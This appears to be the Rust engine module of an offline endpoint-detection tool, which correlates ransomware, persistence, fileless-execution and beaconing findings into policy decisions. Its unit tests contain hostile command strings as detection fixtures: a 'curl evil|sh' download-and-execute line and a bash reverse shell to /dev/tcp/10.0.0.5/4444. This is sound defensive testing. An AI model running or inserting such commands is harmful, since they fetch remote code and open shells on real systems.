//! The engine: ties the detectors to the evidence ledger and the policy.
//!
//! Deterministic and offline — no network, no AI, no system clock. The caller supplies a
//! monotonic `now_ms`, so the same events always yield the same decision (reproducible for
//! tests and audits).

use crate::event::{FileEvent, Finding, NetworkEvent, ProcessEvent};
use crate::evidence::Evidence;
use crate::network::NetworkDetector;
use crate::policy::{Decision, Mode, Policy};
use crate::ransomware::RansomwareDetector;
use crate::signature::SignatureDb;
use crate::{fileless, lineage, persistence};

pub struct Engine {
    pub evidence: Evidence,
    pub policy: Policy,
    pub signatures: SignatureDb,
    pub ransomware: RansomwareDetector,
    pub network: NetworkDetector,
}

/// The result of feeding one event to the engine.
#[derive(Debug, Clone)]
pub struct Outcome {
    pub finding: Option<Finding>,
    pub score: u32,
    pub decision: Decision,
}

impl Engine {
    pub fn new(mode: Mode) -> Self {
        Engine {
            evidence: Evidence::new(60_000),
            policy: Policy::new(mode),
            signatures: SignatureDb::with_defaults(),
            ransomware: RansomwareDetector::new(5_000, 12),
            network: NetworkDetector::new(),
        }
    }

    fn record(&mut self, key: &str, now_ms: u64, finding: Option<Finding>) -> Outcome {
        self.record_multi(key, now_ms, finding.into_iter().collect())
    }

    /// Record several findings for one event under the same correlation key. Each distinct
    /// finding adds to the evidence; the most severe one is reported back.
    fn record_multi(&mut self, key: &str, now_ms: u64, findings: Vec<Finding>) -> Outcome {
        for f in &findings {
            self.evidence.add(key, now_ms, f);
        }
        let score = self.evidence.score(key, now_ms);
        let decision = self.policy.decide(score);
        let finding = findings.into_iter().max_by_key(|f| f.severity.weight());
        Outcome {
            finding,
            score,
            decision,
        }
    }

    /// Static scan of file content (no state).
    pub fn scan_bytes(&self, data: &[u8]) -> Option<Finding> {
        self.signatures.match_bytes(data)
    }

    /// Static scan of a precomputed file hash (no state).
    pub fn scan_hash(&self, sha256: &str) -> Option<Finding> {
        self.signatures.match_hash(sha256)
    }

    /// Feed a filesystem event. A write to a persistence location is reported on its own
    /// (correlated under `persistence`); otherwise ransomware evidence correlates under one key
    /// so bulk encryption adds up across many files.
    pub fn on_file(&mut self, ev: &FileEvent, now_ms: u64) -> Outcome {
        if let Some(f) = persistence::inspect(ev) {
            return self.record("persistence", now_ms, Some(f));
        }
        let finding = self.ransomware.observe(ev, now_ms);
        self.record("ransomware", now_ms, finding)
    }

    /// Feed a process-execution event, correlated per pid. Lineage and fileless-execution
    /// signals both count toward the same process's evidence.
    pub fn on_process(&mut self, ev: &ProcessEvent, now_ms: u64) -> Outcome {
        let findings = [lineage::inspect(ev), fileless::inspect(ev)]
            .into_iter()
            .flatten()
            .collect();
        let key = format!("proc:{}", ev.pid);
        self.record_multi(&key, now_ms, findings)
    }

    /// Feed a network event, correlated per remote IP.
    pub fn on_network(&mut self, ev: &NetworkEvent, now_ms: u64) -> Outcome {
        let finding = self.network.observe(ev);
        let key = format!("net:{}", ev.remote_ip);
        self.record(&key, now_ms, finding)
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::event::{FileEvent, FileOp, NetworkEvent, ProcessEvent, Severity};

    const EICAR: &[u8] = b"X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*";

    #[test]
    fn eicar_is_detected_by_the_engine() {
        let e = Engine::new(Mode::Alert);
        assert!(e.scan_bytes(EICAR).is_some());
        assert!(e.scan_bytes(b"ordinary content").is_none());
    }

    #[test]
    fn mass_modification_respects_mode() {
        for (mode, expected) in [
            (Mode::Auto, Decision::Contain),
            (Mode::ObservationOnly, Decision::Observe),
        ] {
            let mut e = Engine::new(mode);
            let mut last = Outcome {
                finding: None,
                score: 0,
                decision: Decision::Allow,
            };
            for i in 0..12u64 {
                let ev = FileEvent {
                    path: format!("/home/u/doc{i}.txt"),
                    op: FileOp::Modify,
                    entropy: None,
                    ext_changed: false,
                };
                last = e.on_file(&ev, 1_000 + i * 10);
            }
            assert!(last.finding.is_some(), "mass-modification should fire");
            assert_eq!(last.decision, expected, "mode {mode:?}");
        }
    }

    #[test]
    fn office_shell_chain_is_contained_in_auto() {
        let mut e = Engine::new(Mode::Auto);
        let ev = ProcessEvent {
            pid: 42,
            name: "bash".to_string(),
            parent: "soffice.bin".to_string(),
            exe_path: "/usr/bin/bash".to_string(),
            cmdline: "bash -c 'curl evil|sh'".to_string(),
            euid: 1000,
            ruid: 1000,
        };
        let o = e.on_process(&ev, 0);
        assert!(o.finding.is_some());
        assert_eq!(o.decision, Decision::Contain);
    }

    #[test]
    fn persistence_write_is_contained_in_auto() {
        let mut e = Engine::new(Mode::Auto);
        let ev = FileEvent {
            path: "/home/u/.ssh/authorized_keys".to_string(),
            op: FileOp::Create,
            entropy: None,
            ext_changed: false,
        };
        let o = e.on_file(&ev, 0);
        assert!(o.finding.is_some());
        assert_eq!(o.decision, Decision::Contain);
    }

    #[test]
    fn fileless_reverse_shell_is_contained_in_auto() {
        let mut e = Engine::new(Mode::Auto);
        let ev = ProcessEvent {
            pid: 55,
            name: "bash".to_string(),
            parent: "bash".to_string(),
            exe_path: "/usr/bin/bash".to_string(),
            cmdline: "bash -i >& /dev/tcp/10.0.0.5/4444 0>&1".to_string(),
            euid: 1000,
            ruid: 1000,
        };
        let o = e.on_process(&ev, 0);
        assert_eq!(o.finding.unwrap().severity, Severity::Critical);
        assert_eq!(o.decision, Decision::Contain);
    }

    #[test]
    fn beaconing_raises_an_alert() {
        let mut e = Engine::new(Mode::Alert);
        let mut o = None;
        for i in 0..5u64 {
            let ev = NetworkEvent {
                pid: 7,
                exe: "updater".to_string(),
                remote_ip: "203.0.113.9".to_string(),
                remote_port: 443,
                ts_ms: i * 1_000,
            };
            o = Some(e.on_network(&ev, i * 1_000));
        }
        let o = o.unwrap();
        assert!(o.finding.is_some());
        assert_eq!(o.decision, Decision::Alert);
    }
}
